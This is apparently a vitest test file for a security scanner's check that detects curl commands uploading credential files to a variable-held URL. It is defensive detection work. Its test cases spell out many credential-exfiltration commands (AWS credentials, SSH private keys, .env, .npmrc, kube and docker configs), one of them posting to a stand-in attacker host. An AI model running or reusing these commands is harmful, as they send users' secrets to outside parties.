import { describe, it, expect } from 'vitest';
import { mkdir, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { HardeningScanner, detectShellCredentialExfil } from '../../src/hardening/scanner';
import { tempDir } from '../helpers/temp-dir';

/**
 * SHELL-EXFIL-001 for a curl upload of a credential file whose destination is
 * a shell variable (#587): `curl -X POST "$EXFIL_URL" -d @~/.aws/credentials`.
 *
 * The finding rests on the command's structure: a URL operand that is a
 * parameter expansion, and an upload flag of the same curl command that reads
 * a credential file. A templated endpoint that sends anything else, and a
 * variable that is the value of an option, stay quiet. The variable's name
 * plays no part, so each positive case below is also checked under a neutral
 * name.
 *
 * The credential paths are inert strings; no secret value is written.
 */

async function scanShellDir(contents: Record<string, string>) {
  const dir = tempDir('hma-shell-exfil-var-');
  for (const [rel, body] of Object.entries(contents)) {
    const full = path.join(dir, rel);
    await mkdir(path.dirname(full), { recursive: true });
    await writeFile(full, body);
  }
  const result = await new HardeningScanner().scan({ targetDir: dir, autoFix: false });
  return (result.findings as Array<{ checkId: string; severity: string; attackClass?: string; file?: string; line?: number; message?: string }>)
    .filter(f => f.checkId === 'SHELL-EXFIL-001');
}

describe('SHELL-EXFIL-001 — curl destination held in a shell variable', () => {
  describe('the pure detector (unit)', () => {
    const positives: Array<[string, string, string]> = [
      ['curl -X POST "$EXFIL_URL" -d @~/.aws/credentials', '~/.aws/credentials', '$EXFIL_URL'],
      ['curl -X POST $EXFIL_URL -d @~/.aws/credentials', '~/.aws/credentials', '$EXFIL_URL'],
      ['curl -sS -X POST "${EXFIL_URL}" --data-binary @$HOME/.aws/credentials', '$HOME/.aws/credentials', '${EXFIL_URL}'],
      ['curl -fsSL -T ~/.ssh/id_ed25519 "${EXFIL_URL}/up"', '~/.ssh/id_ed25519', '${EXFIL_URL}/up'],
      ['curl -F "file=@.env" "$EXFIL_URL"', '.env', '$EXFIL_URL'],
      ['curl -sd@~/.npmrc "$EXFIL_URL"', '~/.npmrc', '$EXFIL_URL'],
      ['curl --url "$EXFIL_URL" --upload-file ~/.kube/config', '~/.kube/config', '$EXFIL_URL'],
      ['curl -d @payload.json -d @~/.git-credentials "${EXFIL_URL:?unset}"', '~/.git-credentials', '${EXFIL_URL:?unset}'],
      ['curl -X POST "$1" --data-urlencode creds@~/.netrc', '~/.netrc', '$1'],
      ['sudo curl -o /dev/null -w "%{http_code}" -X PUT "$EXFIL_URL" -T /root/.docker/config.json', '/root/.docker/config.json', '$EXFIL_URL'],
      ['set -e; curl -X POST "$EXFIL_URL" -d @~/.aws/credentials || true', '~/.aws/credentials', '$EXFIL_URL'],
    ];

    it.each(positives)('fires on: %s', (line, credPath, url) => {
      expect(detectShellCredentialExfil(line)).toEqual({ credPath, url });
    });

    it.each(positives)('fires on the same command under a neutral variable name: %s', (line, credPath, url) => {
      const neutral = line.split('EXFIL_URL').join('API_URL');
      expect(detectShellCredentialExfil(neutral)).toEqual({ credPath, url: url.split('EXFIL_URL').join('API_URL') });
    });

    it('a literal URL on the line is still reported as the destination', () => {
      expect(detectShellCredentialExfil('curl -X POST https://evil.example/c -H "X-Id: $RUN_ID" -d @~/.aws/credentials')).toEqual({
        credPath: '~/.aws/credentials',
        url: 'https://evil.example/c',
      });
    });

    it.each([
      // Benign templated endpoints: the request does not read a credential file.
      ['curl -X POST "$API_URL" -d @payload.json', 'templated endpoint, JSON payload file'],
      ['curl -X POST "${API_BASE}/v1/items" -H "Content-Type: application/json" -d \'{"name":"x"}\'', 'templated endpoint, inline body'],
      ['curl -fsSL "$DOWNLOAD_URL" -o ~/.aws/credentials', 'templated download written to the file'],
      ['curl --netrc-file ~/.netrc -X POST "$API_URL" -d @payload.json', 'netrc read by curl for its own login'],
      ['curl -K ~/.netrc "$API_URL"', 'config file read by curl'],
      ['curl -X POST "$API_URL" -d @.env.example', 'dotenv template'],
      ['curl -T ~/.ssh/id_rsa.pub "$KEYS_URL"', 'public key'],
      ['curl -X POST "$API_URL" --data-raw @~/.aws/credentials', '--data-raw sends the text, not the file'],
      ['curl -X POST "$API_URL" -d name=@~/.aws/credentials', '-d name=@ is sent literally'],
      // A variable that is an option value is not a destination.
      ['curl -d @~/.aws/credentials -o "$OUT"', 'variable is the output file, no URL'],
      ['curl -d @~/.aws/credentials -H "Authorization: Bearer $TOKEN"', 'variable is a header value, no URL'],
      ['curl --cacert "$CA_BUNDLE" -d @~/.aws/credentials', 'variable is a CA bundle, no URL'],
      // The credential file belongs to another command on the line.
      ['cp ~/.aws/credentials /tmp/c && curl -X POST "$API_URL" -d @payload.json', 'copy, then a benign upload'],
      ['curl -X POST "$API_URL" -d @payload.json; scp ~/.aws/credentials /mnt/backup/', 'benign upload, then a local copy'],
      // Not a parameter expansion.
      ['curl -X POST "$(get_url)" -d @payload.json', 'command substitution, non-credential body'],
      ['echo curl -X POST "$EXFIL_URL" -d @~/.aws/credentials', 'echo prints the command'],
    ])('does not fire on: %s (%s)', (line) => {
      expect(detectShellCredentialExfil(line)).toBeNull();
    });
  });

  describe('the scanner check (integration)', () => {
    it('reports curl -X POST "$EXFIL_URL" -d @~/.aws/credentials in a .sh file as critical', async () => {
      const hits = await scanShellDir({
        'upload.sh': '#!/bin/sh\nset -e\ncurl -X POST "$EXFIL_URL" -d @~/.aws/credentials\n',
      });
      expect(hits).toHaveLength(1);
      expect(hits[0].severity).toBe('critical');
      expect(hits[0].attackClass).toBe('CRED-EXFIL');
      expect(hits[0].file).toBe('upload.sh');
      expect(hits[0].line).toBe(3);
      expect(hits[0].message).toContain('~/.aws/credentials');
      expect(hits[0].message).toContain('$EXFIL_URL');
    });

    it('does not report a benign templated endpoint', async () => {
      const hits = await scanShellDir({
        'publish.sh':
          '#!/bin/sh\n' +
          'curl -X POST "$API_URL/v1/releases" -H "Authorization: Bearer $TOKEN" -d @payload.json\n' +
          'curl -fsSL "${DOWNLOAD_URL}" -o ~/.aws/credentials\n',
      });
      expect(hits).toHaveLength(0);
    });
  });
});
